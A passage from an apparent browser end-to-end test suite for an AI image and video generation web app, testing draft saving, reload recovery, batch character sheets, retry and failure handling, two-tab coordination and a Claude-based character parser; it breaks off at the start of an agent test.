    await p.js(`agentClose(); document.querySelector('#history .claim-id').value = 'task-1'`);
    await p.click('#history .claim-btn');
    await p.until('state.hist.length === 1', 'the found result');
    await p.click('#agentOpenBtn');
    await p.until(`!!document.querySelector('.agent-plan .pill.ok')`, 'the finished plan');
    same(p.kie.created.length, 1, 'paid tasks in the end');
  },

  // the page closes between saving a result and crossing off its job; and background results leave typed text alone
  async 'refresh-saving'(p) {
    await p.click('[data-mode="character"]');
    await p.type('charName', 'Meena');
    await p.type('charDesc', 'mustard kurta');
    await p.type('prompt', 'Front view');
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs()[0]?.taskIds.length === 1', 'the task to be remembered');
    const record = await p.js(`localStorage.getItem('kie_pending_jobs')`);
    p.kie.finish = true;
    await p.until('state.hist.length === 1 && !loadJobs().length', 'the picture');
    same(await p.js('[state.chars.length, state.chars[0].refs.length, state.hist[0].credits, state.hist[0].costTime]'), [1, 1, 12, 40], 'characters, pictures, credits, seconds');
    const files = await p.js(`dbGetAll('blobs').then(all => all.length)`);
    await p.js(`localStorage.setItem('kie_pending_jobs', ${JSON.stringify(record)})`);
    await p.reload();
    await p.until('!loadJobs().length', 'the job to be crossed off');
    same(await p.js(`dbGetAll('blobs').then(all => [state.chars.length, state.chars[0].refs.length, state.hist.length, all.length])`), [1, 1, 1, files], 'characters, pictures in it, history, files');

    // notes typed while a picture is on its way
    same(await p.js('[$("charManageSelect").value === state.chars[0].id, $("charDesc").value]'), [true, 'mustard kurta'], 'the open character after the reload');
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs()[0]?.taskIds.length === 1', 'the second task');
    await p.type('charDesc', 'mustard kurta, torn sleeve');
    p.kie.finish = true;
    await p.until('state.chars[0].refs.length === 2', 'the second picture');
    await p.until('!imageRunning', 'the end');
    same(await p.js(`[$('charDesc').value, state.chars[0].desc, document.querySelectorAll('#charRefsGrid .thumb-item').length]`), ['mustard kurta, torn sleeve', 'mustard kurta', 2], 'typed notes, saved notes, thumbnails');
  },

  // what was typed, chosen and attached is there again: after a reload, and in a new tab
  async 'draft'(p) {
    const file = name => `new File([Uint8Array.from(atob('${png().toString('base64')}'), c => c.charCodeAt(0))], '${name}', { type: 'image/png' })`;
    await p.js(`(async () => {
      for (const [id, name] of [['char_a', 'Asha'], ['char_b', 'Bala']]) await dbPut('characters', { id, name, desc: name + ' notes', refs: [], createdAt: 1 });
      await reloadDataFromDB();
      selectModel('seedream55'); chosenOf().aspect_ratio = '16:9';
      selectModel('kling40'); chosenOf().aspect_ratio = '9:16';
      Object.assign(state.subjectsByModel, { kling40: [{ ...newSubject('hero'), desc: 'tall', images: [await makeUploadItem(${file('hero.png')}, 'image')] }] });
      await addFilesToRefs([${file('one.png')}, ${file('two.png')}]);
      setMode('scene'); state.selectedSceneChars.add('char_b'); renderSceneCharPicker();
      setVariationCount(2);
      setActiveStudio('video');
      selectVidModel('veo31_gen');
      await addFilesToVidSlot('firstFrame', [${file('start.png')}], 'image');
      selectVidModel('kling_30'); setVidMode('storyboard');
      vidState.shots = [{ duration: 4, prompt: 'She opens the door' }, { duration: 5, prompt: 'Nobody is there' }]; renderVidShots();
      vidChosen().aspect_ratio = '9:16'; validateVidLive();
    })()`);
    await p.type('vidPrompt', 'A door at night');
    await showButton(p, 'vidExtra');
    await p.type('vidExtra', '{"seed": 7}');
    await showButton(p, 'vidPreviewPayloadBtn');
    const video = await preview(p, 'vidPreviewPayloadBtn', 'vidPayloadPreview');
    await p.click('.studio-btn[data-studio="image"]');
    await p.type('prompt', '@hero கதவை திறக்கிறார்');
    await p.type('endPrompt', 'The door is open');
    await showButton(p, 'extra');
    await p.type('extra', '{"nsfw_checker": true}');
    await showButton(p, 'previewPayloadBtn');
    const image = await preview(p, 'previewPayloadBtn', 'payloadPreview');
    const composer = `JSON.stringify([state.modelKey, state.mode, [...state.selectedSceneChars], state.refs.map(r => r.name), $('endPrompt').value, $('varCount').value,
      state.chosenByModel.seedream55.aspect_ratio, vidState.modelKey, vidState.vidMode, vidState.shots, vidState.slotsByModel.veo31_gen.firstFrame.map(f => f.name)])`;
    const before = await p.js(composer);

    const check = async (tab, what) => {
      await tab.until('draftReady', 'the draft');
      same(await tab.js(composer), before, 'the composer ' + what);
      await tab.click('.studio-btn[data-studio="image"]');
      await showButton(tab, 'previewPayloadBtn');
      same(await preview(tab, 'previewPayloadBtn', 'payloadPreview'), image, 'the image request ' + what);
      same(await tab.js(`document.querySelectorAll('#refs .thumb-item img').length`), 2, 'reference pictures drawn ' + what);
      await tab.click('.studio-btn[data-studio="video"]');
      await showButton(tab, 'vidPreviewPayloadBtn');
      same(await preview(tab, 'vidPreviewPayloadBtn', 'vidPayloadPreview'), video, 'the video request ' + what);
    };
    await p.reload();
    await check(p, 'after a reload');
    const stored = await p.js(`localStorage.getItem('kie_draft')`);
    assert(!stored.includes('kie-test') && !stored.includes('claude-test'), 'an API key is in the draft');

    // the browser was closed: only localStorage is left
    await p.js(`draftReady = false; sessionStorage.clear()`);
    await p.reload();
    await check(p, 'after closing the browser');
    // another tab wrote its own draft last: this tab keeps its own
    await p.js(`draftSave(); draftReady = false; localStorage.setItem('kie_draft', JSON.stringify({ image: { prompt: 'other tab', modelKey: 'nb3' }, video: {} }))`);
    await p.reload();
    await check(p, 'beside another tab');

    // a deleted file, a deleted character, a model that is gone and a mask that has run out
    await p.click('.studio-btn[data-studio="image"]');
    await p.js(`(async () => {
      await dbDel('blobs', state.refs[0].blobId);
      state.refs[0].uploadedAt = 1;
      await dbDel('characters', 'char_b');
      state.chosenByModel.nb3 = { mask_url: 'https://files.fake/mask.png' }; state.maskLinks['https://files.fake/mask.png'] = 1;
      state.modelKey = 'model_that_is_gone';
      draftSave(); draftReady = false;
    })()`);
    await p.reload();
    await p.until('draftReady', 'the draft');
    same(await p.js(`[state.modelKey, $('prompt').value, state.refs.map(r => r.name), state.selectedSceneChars.size, state.chosenByModel.nb3.mask_url || '']`),
      ['nb3', '@hero கதவை திறக்கிறார்', ['two.png'], 0, ''], 'what is left');
    for (const text of ['1 attached file is no longer here', 'not in the app any more', 'mask from last time has expired'])
      assert(await p.js(`testToasts.some(t => t.includes(${JSON.stringify(text)}))`), 'no message: ' + text);

    // name and notes that were not saved yet, for an open character
    await p.click('[data-mode="character"]');
    await p.js(`state.activeCharId = 'char_a'; renderCharManagePanel()`);
    await p.type('charDesc', 'Asha in the rain');
    await p.reload();
    await p.until('draftReady', 'the draft');
    same(await p.js(`[state.activeCharId, $('charName').value, $('charDesc').value, state.chars[0].desc]`), ['char_a', 'Asha', 'Asha in the rain', 'Asha notes'], 'notes that were not saved');

    await p.click('#clearComposerBtn');
    await p.click('.studio-btn[data-studio="video"]');
    await p.click('#vidClearComposerBtn');
    await p.reload();
    await p.until('draftReady', 'the draft');
    same(await p.js(`[$('prompt').value, $('extra').value, state.refs.length, $('vidPrompt').value, $('vidExtra').value, vidState.shots.map(s => s.prompt), Object.keys(draftNow().video.slots).length, vidState.modelKey, vidChosen().aspect_ratio]`),
      ['', '', 0, '', '', ['', ''], 0, 'kling_30', '9:16'], 'after Clear composer');
  },

  // three characters, three pictures of each, one press
  async 'sheet-run'(p) {
    await openList(p);
    await p.js(`addFilesToRefs([new File([Uint8Array.from(atob('${png().toString('base64')}'), c => c.charCodeAt(0))], 'room.png', { type: 'image/png' })])`);
    await p.type('prompt', 'Soft film look.');
    same([await label(p), await p.js(`$('sheetCostText').textContent`)], ['Make 9 pictures', '3 characters, 9 pictures · price not known yet'], 'the button and the price');
    await p.until(`$('sheetBalance').textContent.includes('1000')`, 'the Kie balance');
    p.kie.finish = t => !t.input.prompt.includes('three-quarter');   // the second picture arrives last
    await p.click('#go', 2);
    await p.until('state.hist.length === 6', 'the pictures that do not wait for the slow ones');
    p.kie.finish = true;
    await listDone(p);
    same(p.kie.created.length, 9, 'paid tasks');
    const shared = p.kie.uploads[0].link;
    same(p.kie.uploads.length, 1, 'uploads of the shared reference');
    const texts = await p.js('SHEET_POSES.map(x => x.text)');
    for (const [name, notes] of CAST.split('\n').map(line => line.split(': '))) {
      const mine = p.kie.created.map((t, i) => ({ ...t.input, nr: i + 1 })).filter(t => t.prompt.includes(name));
      const by = i => mine.find(t => t.prompt === `Keep this character identical (${name}: ${notes}). ${texts[i]} Soft film look.`);
      same(by(0).image_input, [shared], name + ': references of the front');
      for (const i of [1, 2]) same(by(i).image_input, [`https://files.fake/task-${by(0).nr}.png`, shared], `${name}: references of picture ${i + 1}`);
    }
    same(await castPictures(p), { Kavitha: POSES, Meena: POSES, Ravi: POSES }, 'pictures of the characters');
    same([await picStates(p), await p.js('[state.hist.length, loadJobs().length]')], [Array(3).fill('done done done'), [9, 0]], 'the list, history and open jobs');
    same(await label(p), 'Nothing left to make', 'the button at the end');
    await p.click('#go');
    await sleep(200);
    same(p.kie.created.length, 9, 'paid tasks after one more press');

    // a character that is saved already, two variations
    await p.click('#sheetNewBtn');
    await openList(p, 'meena', ['front', 'side']);
    await p.click('.var-seg-btn[data-var="2"]');
    same([await label(p), await p.js(`[$('sheetCostText').textContent, document.querySelector('.sheet-hint').textContent, document.querySelectorAll('.sheet-thumb').length]`)],
      ['Make 4 pictures', ['1 character, 4 pictures · about 48 credits (12 each last time)', 'Already saved. The pictures are added to Meena.', 3]], 'a saved character');
    await p.js('state.refs = []; renderRefs(); validateLive()');
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length, await p.js('state.chars.length')], [13, 3], 'paid tasks and characters');
    same(await castPictures(p), { Kavitha: POSES, Meena: [...POSES, 'front', 'side'], Ravi: POSES }, 'pictures added to the saved character');
    await p.click(tile(1, 2) + ' .sheet-other:nth-child(2)');
    await p.until(`state.chars.find(c => c.name === 'Meena').refs[4].blobId === state.hist[0].outputs[1].blobId`, 'the other variation in the character');
    // other options cost something else
    await p.js(`chosenOf().resolution = '4K'; validateLive()`);
    await p.click('#sheetNewBtn');
    await openList(p, 'Asha: red coat', ['front']);
    same(await p.js(`$('sheetCostText').textContent`), '1 character, 2 pictures · price not known yet', 'the price with another resolution');
    await p.click(`[data-sheet-style="photo"]`);
    await p.click(`[data-sheet-style="anime"]`);
    same(await p.js(`$('prompt').value === 'Soft film look. ' + SHEET_STYLES.anime`), true, 'the text after choosing a style twice');
  },

  // a character with photos of its own, and a picture the user describes
  async 'sheet-photos'(p) {
    await p.type('prompt', 'A stone wall');
    await p.click('#go');
    await p.until('state.hist.length === 1', 'a picture in history');
    await p.type('prompt', '');
    await openList(p, 'Meena: 27', ['side']);
    await p.js(`sheetAddPhotos(sheet.rows[0].id, ['a.png', 'b.png'].map(name => new File([Uint8Array.from(atob('${png().toString('base64')}'), c => c.charCodeAt(0))], name, { type: 'image/png' })))`);
    await p.click('.sheet-thumb:nth-child(1) .sheet-thumb-x');
    await p.click('.sheet-pick');
    await p.click('#assetPickerGrid .asset-tile');
    await p.until(`sheet.rows[0].photos.length === 2`, 'the picture from the studio');
    await p.js(`$('assetPickerModal').hidden = true`);
    await p.click('#sheetPoseAdd');
    same(await p.js(`$('modelWarn').textContent`), 'Write what the picture "Own 1" shows.', 'the warning about an empty text');
    await p.send('Input.insertText', { text: 'The same character from behind.' });
    same(await label(p), 'Make 2 pictures', 'the button');
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().filter(j => j.taskIds.length).length === 2', 'both pictures at once');
    const photos = [p.kie.uploads[1].link, 'https://files.fake/task-1.png'];
    same(p.kie.created.slice(1).map(t => t.input.image_input), [photos, photos], 'their references');
    assert(p.kie.created[2].input.prompt === 'Keep this character identical (Meena: 27). The same character from behind.', 'the text of the own picture: ' + p.kie.created[2].input.prompt);
    p.kie.finish = true;
    await listDone(p);
    const { Meena } = await castPictures(p);
    same([Meena.length, Meena.slice(0, 3)], [4, ['own', 'own', 'side']], 'the character: its photos first, then the pictures');
    // an old result can be deleted without losing the photo it gave
    await p.js(`removeHistoryEntries('image', [state.hist.find(h => !h.sheet)], 'Delete?')`);
    assert(await p.js(`getBlobRecord(state.chars[0].refs[1].blobId).then(b => !!b)`), 'the photo of the character was deleted with the old result');
  },

  // the list sends exactly what one picture made by hand sends
  async 'sheet-same-request'(p) {
    await p.click('[data-mode="character"]');
    const cases = [
      ['nb3', { aspect_ratio: '16:9' }, '', '', false], ['seedream55', { aspect_ratio: '9:16' }, '{"seed": 7}', '', false],
      ['kling40', {}, '', '', true], ['gpt26_sunburst', {}, '', '', false], ['nb3', {}, '{"seed": 7}', 'my/own-model', false],
      ['ideo_char', {}, '', '', false, 'alone'], ['ideo_v3', {}, '', '', false, 'alone']   // these take one reference
    ];
    await p.js(`(async () => {
      const file = name => new File([Uint8Array.from(atob('${png(400, 400).toString('base64')}'), c => c.charCodeAt(0))], name, { type: 'image/png' });
      window.own = await makeUploadItem(file('own.png'), 'image');
      await addFilesToRefs([file('room.png')]);
      window.lamp = { ...newSubject('lamp'), desc: 'brass lamp', images: [await makeUploadItem(file('a.png'), 'image'), await makeUploadItem(file('b.png'), 'image')] };
    })()`);
    for (const [key, options, extra, customId, element, alone] of cases) {
      const sent = {};
      for (const many of [false, true]) {
        const nr = p.kie.created.length;
        await p.js(`(async () => {
          await dbClear('characters');
          await dbPut('characters', { id: 'char_m', name: 'Meena', desc: '27, mustard kurta', refs: [{ ...own }], createdAt: 1 });
          state.activeCharId = 'char_m';
          await reloadDataFromDB();
          state.chosenByModel = { ${key}: ${JSON.stringify(options)} };
          state.subjectsByModel = ${element} ? { ${key}: [lamp] } : {};
          window.room ||= state.refs[0];
          state.refs = ${!!alone} ? [] : [room];
          selectModel('${key}');
          $('customId').value = '${customId}'; $('extra').value = '${extra}';
          $('prompt').value = ${many} ? 'Soft film look${element ? ', @lamp' : ''}.' : SHEET_POSES[0].text + ' Soft film look${element ? ', @lamp' : ''}.';
          sheet = sheetNew({ rows: [sheetNewRow({ name: 'Meena' })], poses: SHEET_POSES.map((x, i) => ({ ...x, on: !i })) });
          await renderCharManagePanel();
          setCharMany(${many});
        })()`);
        same(await p.js(`$('modelWarnBox').hidden || $('modelWarn').textContent`), true, key + ': warnings');
        await p.click('#go');
        await p.until(`!imageRunning && !sheetRunner && state.hist.length === ${nr + 1}`, key + ': the picture');
        same(p.kie.created.length, nr + 1, key + ': paid tasks');
        sent[many] = p.kie.created[nr];
      }
      same(sent.true, sent.false, key + ': the request of the list, compared with one picture by hand');
      assert(JSON.stringify(sent.true).includes('upload'), key + ': no reference was sent');
    }
  },

  // a list that was cut off by a reload: nothing twice, nothing forgotten
  async 'sheet-reload'(p) {
    await openList(p);
    await p.type('prompt', 'Soft film look.');
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().filter(j => j.taskIds.length).length === 3', 'the three fronts at Kie');
    p.dialogs.length = 0;
    await p.reload();
    same(p.dialogs, ['beforeunload'], 'the question before leaving');
    await p.until('!sheet.running && !sheetElsewhere && activeJobs.size === 3', 'the list to know that it was cut off');
    same([await label(p), await picStates(p)], ['Continue (6 left)', Array(3).fill('waiting todo todo')], 'the list after the reload');
    p.kie.finish = t => t.input.prompt.includes('Meena');
    await p.until('state.hist.length === 1', 'the picture that was waiting');
    await p.type('prompt', 'Another text in the composer.');
    await sleep(200);
    same(p.kie.created.length, 3, 'paid tasks before Continue');
    assert(await p.js(`!$('sheetUses').hidden && !$('sheetUseComposer').hidden && $('sheetUsesText').textContent.includes('Soft film look')`), 'the list does not show what it was started with');
    await p.click('#go');
    p.kie.finish = true;
    await listDone(p);
    same([p.kie.created.length, new Set(p.kie.created.map(t => t.input.prompt)).size], [9, 9], 'paid tasks and different texts');
    assert(p.kie.created.every(t => t.input.prompt.endsWith('Soft film look.')), 'the settings of the first press were not kept');
    same(await castPictures(p), { Kavitha: POSES, Meena: POSES, Ravi: POSES }, 'pictures of the characters');

    // the page closes before Kie answers
    await p.click('#sheetNewBtn');
    await openList(p, 'Asha: red coat', ['front']);
    p.kie.holdAnswers = 1;
    await p.click('#go');
    for (let i = 0; i < 100 && p.kie.created.length < 10; i++) await sleep(40);
    await p.reload();
    await p.until(`!!document.querySelector('.sheet-unknown')`, 'the question about the picture that is not known');
    same(await label(p), 'Nothing left to make', 'the button with a picture that is not known');
    await p.js(`document.querySelector('.sheet-unknown .claim-id').value = 'task-10'`);
    await p.click('.sheet-found');
    await p.until('state.hist.length === 10 && !loadJobs().length', 'the found picture');
    same([p.kie.created.length, (await castPictures(p)).Asha, await picStates(p)], [10, ['front'], ['done']], 'after "I found it"');

    // what was typed is there again, and typing goes on while pictures arrive
    await p.click('#sheetNewBtn');
    await openList(p, 'Bala: blue shirt', ['front']);
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs()[0]?.taskIds.length === 1', 'the task');
    await p.click('#sheetAddBtn');
    await p.send('Input.insertText', { text: 'Chitra' });
    p.kie.finish = true;
    await listDone(p);
    await p.send('Input.insertText', { text: ' (old)' });
    await p.click('#sheetStoryBtn');
    await p.type('sheetBoxText', 'Once upon a time');
    await sleep(100);
    await p.reload();
    await p.until('draftReady', 'the draft');
    same(await p.js(`[state.charMany, sheet.rows.map(r => r.name), $('sheetBoxText').value, $('sheetBoxGo').textContent, $('charMany').hidden]`),
      [true, ['Bala', 'Chitra (old)'], 'Once upon a time', '✨ Find the characters', false], 'the list after a reload');
  },

  async 'sheet-trouble'(p) {
    p.expectErrors();
    // no credits: stop, keep what is made, and send the refused one again on "Continue"
    await openList(p, CAST, ['front']);
    p.kie.refuseNext = [null, { status: 200, body: { code: 402, msg: 'not enough credits' } }];
    await p.click('#go');
    await listDone(p);
    await p.until('state.hist.length === 1', 'the first picture');
    same([p.kie.created.length, await label(p), await p.js(`$('sheetWhy').textContent`)], [2, 'Continue (2 left)', 'not enough credits'], 'after running out of credits');
    p.kie.refuseNext = Array(4).fill({ status: 429, body: { code: 429, msg: 'too many requests' } });
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length, await label(p)], [6, 'Continue (2 left)'], 'after too many requests');
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length, await p.js('state.hist.length'), await picStates(p)], [8, 3, ['done', 'done', 'done']], 'after Continue');

    // one failed picture stops only its own character
    await p.click('#sheetNewBtn');
    await openList(p, 'Asha: red coat\nBala: blue shirt', ['front', 'side']);
    p.kie.failFor = 'Asha';
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length - 8, await picStates(p), await label(p)], [3, ['failed todo', 'done done'], 'Nothing left to make'], 'after a failed face');
    assert(await p.js(`document.querySelector('.sheet-line').textContent.includes('the face was refused')`), 'the reason is not shown');
    p.kie.failFor = '';
    await p.click(tile(1, 1) + ' .btn-xs');
    await listDone(p);
    same([p.kie.created.length - 8, await picStates(p), await label(p)], [4, ['done todo', 'done done'], 'Continue (1 left)'], 'after Again');
    await p.click('#go');
    await listDone(p);
    same(p.kie.created.length - 8, 5, 'paid tasks after Continue');

    // a lost connection: the picture may exist, so nothing sends it again by itself
    await p.click('#sheetNewBtn');
    await openList(p, 'Chitra: green sari\nDeepa: white shirt', ['front']);
    p.kie.refuseNext = ['drop'];
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length - 13, await picStates(p), await label(p)], [1, ['unknown', 'todo'], 'Continue (1 left)'], 'after a lost connection');
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length - 13, await picStates(p)], [2, ['unknown', 'done']], 'after Continue');
    await p.click('.sheet-resend');
    await listDone(p);
    same([p.kie.created.length - 13, await picStates(p), await p.js('loadJobs().length')], [3, ['done', 'done'], 0], 'after "send again"');

    // Stop while Kie does not answer: the page does not hang, and that picture is not known after a reload
    await p.click('#sheetNewBtn');
    await openList(p, 'Diya: red cap\nEka: blue cap', ['front']);
    p.kie.holdAnswers = 1;
    await p.click('#go');
    for (let i = 0; i < 100 && p.kie.created.length < 17; i++) await sleep(40);
    await p.click('#sheetStopBtn');
    await listDone(p);
    await p.reload();
    await p.until(`!!document.querySelector('.sheet-unknown')`, 'the picture that got no answer');
    same([p.kie.created.length - 16, await picStates(p), await label(p)], [1, ['unknown', 'todo'], 'Continue (1 left)'], 'after Stop without an answer');
    await p.click('#sheetNewBtn');
    await p.js('loadJobs().forEach(j => removeJob(j.id)); renderHistory()');

    // Stop: nothing more is sent, what Kie has is collected
    await p.click('#sheetNewBtn');
    await openList(p, 'Esha: red cap\nFarida: blue cap', ['front', 'side']);
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().filter(j => j.taskIds.length).length === 2', 'two tasks');
    await p.click('#sheetStopBtn');
    await listDone(p);
    p.kie.finish = true;
    await p.until('!loadJobs().length', 'the two pictures');
    same([p.kie.created.length - 17, await picStates(p), await label(p)], [2, ['done todo', 'done todo'], 'Continue (2 left)'], 'after Stop');

    // checks before anything is sent
    await p.click('#sheetNewBtn');
    await openList(p, 'Gita: red cap\ngita: blue cap\nHari:', ['front']);
    await p.click('#go');
    await sleep(100);
    same([p.kie.created.length - 19, await p.js(`$('modelWarn').textContent`)], [0, 'Gita is in the list twice. · gita is in the list twice. · Hari: write how they look, or add a photo.'], 'a list with mistakes');
    await p.js(`localStorage.setItem = () => { throw new Error('full'); }; sheet.rows = [sheetNewRow({ name: 'Indu', notes: 'red cap' })]; sheetRender()`);
    await p.js(`Storage.prototype.setItem = () => { throw new Error('full'); }`);
    await p.click('#go');
    await sleep(100);
    same(p.kie.created.length - 19, 0, 'paid tasks when the list cannot be remembered');
  },

  // "Stop after the first picture": only the faces the user likes go on
  async 'sheet-front-first'(p) {
    await openList(p);
    await p.click('#sheetStopFirst');
    same(await label(p), 'Make 3 first pictures', 'the button');
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length, await label(p), await picStates(p)], [3, 'Press Good on a face', Array(3).fill('done todo todo')], 'after the fronts');
    for (const row of [1, 3]) await p.click(tile(row, 1) + ' [aria-pressed="false"]');
    same(await label(p), 'Make the other 4', 'the button after two times Good');
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length, await picStates(p)], [7, ['done done done', 'done todo todo', 'done done done']], 'after the others');
    // a new front takes the place of the old one, and the others say so
    const front = () => p.js(`state.chars.find(c => c.name === 'Meena').refs[0].blobId`), before = await front();
    await p.click(tile(1, 1) + ' .btn-xs:last-child');
    await p.until('sheetRunner', 'the start');
    await listDone(p);
    assert(await front() !== before, 'the new front is not in the character');
    same([p.kie.created.length, (await castPictures(p)).Meena, await p.js('state.hist.length')], [8, POSES, 8], 'after a new front');
    same(await p.js(`[...document.querySelectorAll('.sheet-row:first-child .sheet-pic-state')].map(x => x.textContent)`), ['made', 'older face', 'older face'], 'the marks');
    await p.reload();
    same([await picStates(p), await label(p)], [['done done done', 'done todo todo', 'done done done'], 'Press Good on a face'], 'after a reload');
  },

  async 'sheet-story'(p) {
    same(await p.js(`[
      sheetParse('1. **Meena**: 27, kurta\\n- Kavitha – 45, grey hair\\n   torn sleeve\\n\\nHair: long, black\\nRavi - 30'),
      sheetParse('Name\\tLook\\nMeena\\t27\\tkurta\\nRavi\\t30'),
      sheetParse('Meena\\n27, kurta\\n\\nRavi\\nAge: 30'), sheetParse('Meena\\nRavi'), sheetParse('மீனா: 27 வயது'), sheetParse('Characters:\\nRobo-7: steel body')
    ].map(rows => rows.map(r => r.name + '=' + r.notes).join('|'))`), [
      'Meena=27, kurta|Kavitha=45, grey hair torn sleeve Hair: long, black|Ravi=30', 'Meena=27, kurta|Ravi=30', 'Meena=27, kurta|Ravi=Age: 30', 'Meena=|Ravi=', 'மீனா=27 வயது', 'Robo-7=steel body'
    ], 'pasted lists');

    await p.js(`dbPut('characters', { id: 'char_m', name: 'Meena', desc: '27', refs: [{ blobId: '', remoteUrl: 'https://files.fake/m.png', uploadedAt: Date.now(), name: 'm.png' }], createdAt: 1 }).then(reloadDataFromDB)`);
    await openList(p, 'Kavitha: 45, grey hair');
    const answer = { characters: [
      { name: 'Meena', notes: 'a woman', invented: false }, { name: 'kavitha', notes: 'other notes', invented: false },
      { name: 'Ravi', notes: 'A thin man of 30 in a black shirt.', invented: false }, { name: 'Tiger', notes: 'An old tiger with a torn ear.', invented: true }] };
    for (const effort of ['low', 'high']) {
      await p.js(`window.claudeChoiceReal ||= claudeChoice; claudeChoice = kind => ({ ...claudeChoiceReal(kind), effort: '${effort}' })`);
      p.kie.claudeReplies = [[JSON.stringify(answer)]];
      await p.click('#sheetStoryBtn');
      await p.type('sheetBoxText', 'Meena and Ravi meet a tiger.');
      await p.click('#sheetBoxGo');
      await p.until('!sheetReading', 'Claude');
      same(await p.js(`sheet.rows.map(r => r.name + '=' + r.notes)`), ['Kavitha=45, grey hair', 'Ravi=A thin man of 30 in a black shirt.', 'Tiger=An old tiger with a torn ear.'], `the rows (${effort})`);
    }
    const asked = JSON.stringify(p.kie.claude[0].messages);
    assert(asked.includes('Meena and Ravi meet a tiger.') && asked.includes('<known>\\nKavitha\\nMeena'), 'what Claude was asked: ' + asked);
    same(await p.js(`[...document.querySelectorAll('.sheet-hint')].map(x => x.textContent)`), ['', '', 'Claude chose this look'], 'the hints');
    assert(await p.js(`testToasts.some(t => t.includes('Already here, so not added: Meena, kavitha'))`), 'no message about those that are there');
    same(p.kie.created.length, 0, 'paid tasks');

    // Enhance in a row and on the text for every picture
    p.kie.claudeReplies = [[JSON.stringify({ prompt: 'A very thin man of 30.', notes: [] })]];
    await p.click('.sheet-row:nth-child(2) .sheet-ai');
    await p.until(`sheet.rows[1].notes === 'A very thin man of 30.'`, 'the enhanced notes');
    await p.click('.sheet-row:nth-child(2) .sheet-undo');
    same(await p.js('sheet.rows[1].notes'), 'A thin man of 30 in a black shirt.', 'the notes after Undo');
    p.kie.claudeReplies = [[JSON.stringify({ prompt: 'Soft film look, 35 mm.', notes: [] })]];
    await p.type('prompt', 'film look');
    await p.click('#aiBtnPrompt');
    await p.until(`$('prompt').value === 'Soft film look, 35 mm.'`, 'the enhanced text');
    assert(JSON.stringify(p.kie.claude.at(-1).messages).includes('every picture of 3 different characters'), 'Claude was not told that the text is for a list');

    // the agent: sees the list, and a setup for one character switches to One
    const seen = await p.js('agentStudioState(null).image');
    same([seen.character_list.characters.map(c => c.name), seen.character_list.characters[1].pictures], [['Kavitha', 'Ravi', 'Tiger'], { Front: 'todo', 'Three-quarter': 'todo', 'Full body': 'todo' }], 'what the agent sees');
    p.kie.claudeReplies = [[{ name: 'propose_image_setup', input: { model_key: 'nb3', prompt: 'Front view', mode: 'character', character: { name: 'Uma', appearance_notes: 'red cap', new: true } } }], ['Press Apply.']];
    await p.click('#agentOpenBtn');
    await p.type('agentInput', 'one character');
    await p.click('#agentSendBtn');
    await p.until(`!agentState.busy && !!document.querySelector('.agent-apply')`, 'the setup');
    await p.click('.agent-apply');
    await p.until(`$('charName').value === 'Uma'`, 'the setup in the composer');
    same(await p.js('[state.charMany, sheet.rows.length]'), [false, 3], 'One, and the list is still there');
  },

  // the same list in two tabs
  async 'sheet-two-tabs'(p) {
    await openList(p, 'Meena: 27\nRavi: 30', ['front', 'side']);
    const other = await p.secondTab();
    await other.click('[data-mode="character"]');
    if (!await other.js('state.charMany')) await other.click('#charManyBtn');
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().filter(j => j.taskIds.length).length === 2', 'two tasks');
    await other.until(`$('goLabel').textContent === 'Running in another tab' && $('go').disabled && $('sheetRows').inert`, 'the other tab to wait');
    await other.js('sheetRun()');
    same(p.kie.created.length, 2, 'paid tasks after a press in the other tab');
    p.kie.finish = true;
    await listDone(p);
    await other.until(`!sheetElsewhere && !$('go').disabled && state.hist.length === 4`, 'the other tab to have the pictures');
    same([await castPictures(other), await picStates(other), p.kie.created.length], [{ Meena: ['front', 'side'], Ravi: ['front', 'side'] }, ['done done', 'done done'], 4], 'the other tab');

    // the tab that runs the list is closed: the first one can go on
    await other.click('#sheetNewBtn');
    await openList(other, 'Asha: red\nBala: blue', ['front', 'side']);
    p.kie.finish = false;
    await other.click('#go');
    await other.until('loadJobs().filter(j => j.taskIds.length).length === 2', 'two tasks again');
    await p.until('sheetElsewhere', 'the first tab to wait');
    await other.close();
    await p.until('!sheetElsewhere && activeJobs.size === 2', 'the first tab to take over', 40000);   // Chrome ends a closed tab late when the computer is busy
    p.kie.finish = true;
    await p.until('state.hist.length === 6', 'the two pictures');
    same([p.kie.created.length, await label(p)], [6, 'Continue (2 left)'], 'before Continue');
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length, await picStates(p)], [8, ['done done', 'done done']], 'after Continue');
  },

  // an unclear failure is never sent again; only "too many requests" is
  async 'failures'(p) {
    p.expectErrors();
    const go = async () => { await p.click('#go'); await p.until('imageRunning', 'the start', 2000).catch(() => {}); await p.until('!imageRunning', 'the end'); };
    await p.type('prompt', 'A lamp');
    p.kie.refuseNext = [{ status: 500, body: { code: 500, msg: 'server trouble' } }];
    await go();
    same([p.kie.created.length, await p.js('state.hist.length + loadJobs().length')], [1, 0], 'after a server error: requests, records');
    p.kie.refuseNext = ['drop'];
    await go();
    same([p.kie.created.length, await p.js('state.hist.length + loadJobs().length')], [2, 0], 'after a lost connection: requests, records');
    p.kie.refuseNext = [{ status: 429, body: { code: 429, msg: 'too many requests' } }];
    await go();
    same([p.kie.created.length, await p.js('state.hist.length')], [4, 1], 'after a rate limit: requests, results');
    p.kie.failWith = 'the prompt was refused';
    await go();
    same([p.kie.created.length, await p.js('state.hist.length + loadJobs().length')], [5, 1], 'after a failed task: requests, records');
    assert(await p.js(`testToasts.some(t => t.includes('the prompt was refused'))`), 'the reason of the failure was not shown');
  },

  // the agent fills the composer or runs a plan, but only after the user's own press
  async 'agent'(p) {
    const ask = async (text, replies) => {
      p.kie.claudeReplies = replies;
      const before = await p.js('agentState.chat?.messages.length || 0');
      await p.type('agentInput', text);
